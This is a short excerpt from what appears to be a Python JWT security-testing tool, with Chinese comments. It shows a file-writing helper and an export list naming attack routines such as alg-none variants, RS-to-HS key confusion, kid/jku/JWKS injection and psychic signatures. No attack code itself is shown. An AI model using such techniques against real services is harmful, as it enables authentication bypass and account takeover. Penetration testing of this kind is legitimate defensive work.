    with open(path, "w", encoding="utf-8") as fp:
        fp.write("\n".join(lines))
        fp.write("\n")
    return len(results)


# 暴露给 UI 的总入口
__all__ = [
    "VulnResult",
    "alg_none_variants",
    "no_verify_attack",
    "payload_only_tamper",
    "alg_none_admin_combo",
    "rs_to_hs_confusion",
    "jwks_injection",
    "x5c_x5t_injection",
    "psychic_signatures",
    "null_signature",
    "kid_injection",
    "jku_injection",
    "common_modulus_candidates",
    "time_claim_bypass",
    "claim_abuse",
    "weak_signature",          # 保留 API, UI 不再暴露
    "header_injection_hints",
    "run_all",
    "save_results_to_fuzz",
]